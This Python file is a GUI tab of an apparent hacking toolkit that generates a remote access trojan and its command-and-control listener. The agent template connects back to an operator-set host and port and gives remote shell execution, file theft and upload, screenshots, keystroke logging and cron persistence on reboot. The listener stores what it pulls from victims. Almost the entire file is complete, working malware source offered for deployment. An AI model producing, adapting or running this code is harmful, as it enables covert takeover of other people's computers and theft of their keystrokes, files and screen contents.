"""RAT generator: produces a Python agent + a matching listener.

The agent supports shell, file up/download, screenshot, keylogging and
cron persistence. Generated as source so the operator reviews before use.
"""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

AGENT_SRC = r'''#!/usr/bin/env python3
"""Agent - connects back to __LHOST__:__LPORT__ and executes commands."""
import socket, json, os, sys, time, base64, subprocess, threading

HOST = "__LHOST__"
PORT = __LPORT__
KEYLOG = []
_keylog_on = False


def send(s, obj):
    s.sendall((json.dumps(obj) + "\n").encode())


def recv_line(s):
    buf = b""
    while not buf.endswith(b"\n"):
        c = s.recv(65536)
        if not c:
            return None
        buf += c
    return buf.decode(errors="replace").strip()


def sh(cmd):
    try:
        return subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                       timeout=30).decode(errors="replace")
    except Exception as e:
        return str(e)


def sysinfo():
    import platform
    uid = os.getuid() if hasattr(os, "getuid") else "?"
    return (f"{platform.node()} {platform.system()} {platform.release()} "
            f"{platform.machine()} uid={uid} cwd={os.getcwd()}")


def screenshot():
    try:
        from PIL import ImageGrab
        import io
        b = io.BytesIO()
        ImageGrab.grab().save(b, "PNG")
        return b.getvalue()
    except Exception:
        try:
            out = "/tmp/.ss.png"
            subprocess.run(["scrot", out], timeout=10, check=True)
            return open(out, "rb").read()
        except Exception:
            return None


def start_keylog():
    global _keylog_on
    try:
        from pynput import keyboard
    except Exception:
        return False

    def on_press(key):
        try:
            KEYLOG.append(key.char)
        except AttributeError:
            KEYLOG.append(f"[{key}]")

    def run():
        with keyboard.Listener(on_press=on_press) as l:
            l.join()

    _keylog_on = True
    threading.Thread(target=run, daemon=True).start()
    return True


def persist():
    try:
        line = f"@reboot python3 {os.path.abspath(__file__)} >/dev/null 2>&1"
        cur = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
        if line not in cur:
            subprocess.run(["crontab", "-"], input=cur + line + "\n", text=True)
        return "cron persistence installed"
    except Exception as e:
        return str(e)


def handle(s, msg):
    cmd = msg.get("cmd")
    args = msg.get("args")
    if cmd == "shell":
        return {"ok": True, "out": sh(args)}
    if cmd == "sysinfo":
        return {"ok": True, "out": sysinfo()}
    if cmd == "download":
        try:
            data = open(args, "rb").read()
            return {"ok": True, "file": os.path.basename(args),
                    "data": base64.b64encode(data).decode()}
        except Exception as e:
            return {"ok": False, "out": str(e)}
    if cmd == "upload":
        try:
            open(args["path"], "wb").write(base64.b64decode(args["data"]))
            return {"ok": True, "out": f"wrote {args['path']}"}
        except Exception as e:
            return {"ok": False, "out": str(e)}
    if cmd == "screenshot":
        data = screenshot()
        if data is None:
            return {"ok": False, "out": "no screenshot backend (pip install pillow)"}
        return {"ok": True, "data": base64.b64encode(data).decode()}
    if cmd == "keylog_start":
        ok = start_keylog()
        return {"ok": ok, "out": "keylogger started" if ok else "pynput missing"}
    if cmd == "keylog_dump":
        out = "".join(KEYLOG)
        KEYLOG.clear()
        return {"ok": True, "out": out}
    if cmd == "persist":
        return {"ok": True, "out": persist()}
    if cmd == "exit":
        return {"ok": True, "out": "bye", "exit": True}
    return {"ok": False, "out": "unknown cmd"}


def main():
    while True:
        try:
            s = socket.create_connection((HOST, PORT), timeout=10)
        except Exception:
            time.sleep(5)
            continue
        try:
            while True:
                line = recv_line(s)
                if line is None:
                    break
                try:
                    msg = json.loads(line)
                except Exception:
                    continue
                resp = handle(s, msg)
                send(s, resp)
                if resp.get("exit"):
                    return
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        time.sleep(3)


if __name__ == "__main__":
    main()
'''

LISTENER_SRC = r'''#!/usr/bin/env python3
"""Listener - console c2 for the generated agent."""
import socket, json, base64, threading

HOST = "0.0.0.0"
PORT = __LPORT__
HELP = ("shell <c> | download <f> | upload <remote> <local> | sysinfo | "
        "screenshot | keylog_start | keylog_dump | persist | exit")


def recv_line(conn):
    buf = b""
    while not buf.endswith(b"\n"):
        c = conn.recv(65536)
        if not c:
            return None
        buf += c
    return buf.decode(errors="replace").strip()


def session(conn, addr):
    print(f"[+] session from {addr}")
    try:
        while True:
            cmd = input(f"{addr[0]}> ").strip()
            if not cmd:
                continue
            if cmd.startswith("shell "):
                msg = {"cmd": "shell", "args": cmd[6:]}
            elif cmd.startswith("download "):
                msg = {"cmd": "download", "args": cmd[9:]}
            elif cmd.startswith("upload "):
                parts = cmd.split(" ", 2)
                msg = {"cmd": "upload", "args": {
                    "path": parts[1],
                    "data": base64.b64encode(open(parts[2], "rb").read()).decode()}}
            elif cmd in ("sysinfo", "screenshot", "keylog_start",
                         "keylog_dump", "persist", "exit"):
                msg = {"cmd": cmd}
            else:
                print(HELP)
                continue
            conn.sendall((json.dumps(msg) + "\n").encode())
            resp = recv_line(conn)
            if resp is None:
                print("[!] disconnected")
                break
            r = json.loads(resp)
            if r.get("data") and msg["cmd"] == "screenshot":
                out = f"screenshot_{addr[0]}.png"
                open(out, "wb").write(base64.b64decode(r["data"]))
                print(f"[+] saved {out}")
            elif r.get("data"):
                out = r.get("file", "download.bin")
                open(out, "wb").write(base64.b64decode(r["data"]))
                print(f"[+] saved {out}")
            else:
                print(r.get("out", ""))
            if r.get("exit"):
                break
    except Exception as e:
        print("[!]", e)
    finally:
        conn.close()


def main():
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((HOST, PORT))
    srv.listen(5)
    print(f"[*] listening on {HOST}:{PORT}")
    while True:
        conn, addr = srv.accept()
        threading.Thread(target=session, args=(conn, addr), daemon=True).start()


if __name__ == "__main__":
    main()
'''


def render(template: str, lhost: str, lport: str) -> str:
    return template.replace("__LHOST__", lhost).replace("__LPORT__", lport)


class RatTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "RAT",
                         "Generate a Python remote agent and its console listener "
                         "(shell, files, screenshot, keylog, persistence). "
                         "Review the source before deploying.")
        self.add_input(14)
        self.input.insert("1.0", "# generated agent source appears here")

        self.label("LHOST")
        self.lhost = self.entry(16)
        self.lhost.insert(0, "10.10.14.5")
        self.label("LPORT")
        self.lport = self.entry(6)
        self.lport.insert(0, "4444")

        self.button("Generate Agent", self.gen_agent)
        self.button("Generate Listener", self.gen_listener)
        self.button("Save Agent", self.save_agent)
        self.button("Save Listener", self.save_listener)
        self.button("Clear", self.clear)

        self.log("[rat] generate agent + listener, review, then save. "
                 "agent needs pillow (screenshot) / pynput (keylog) on target.")

    def _host(self) -> str | None:
        h = self.lhost.get().strip()
        p = self.lport.get().strip()
        if not h or not p.isdigit():
            self.log("[!] need valid LHOST and numeric LPORT")
            return None
        return h

    def _show(self, src: str):
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)

    def gen_agent(self):
        h = self._host()
        if not h:
            return
        self._show(render(AGENT_SRC, h, self.lport.get().strip()))
        self.log(f"[+] agent rendered for {h}:{self.lport.get().strip()}")

    def gen_listener(self):
        h = self._host()
        if not h:
            return
        self._show(render(LISTENER_SRC, h, self.lport.get().strip()))
        self.log("[+] listener rendered")

    def _save(self, content: str, default: str):
        path = filedialog.asksaveasfilename(
            initialfile=default, defaultextension=".py",
            filetypes=[("python", "*.py"), ("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(content)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")

    def save_agent(self):
        self._save(self.get_input(), "agent.py")

    def save_listener(self):
        self._save(self.get_input(), "listener.py")
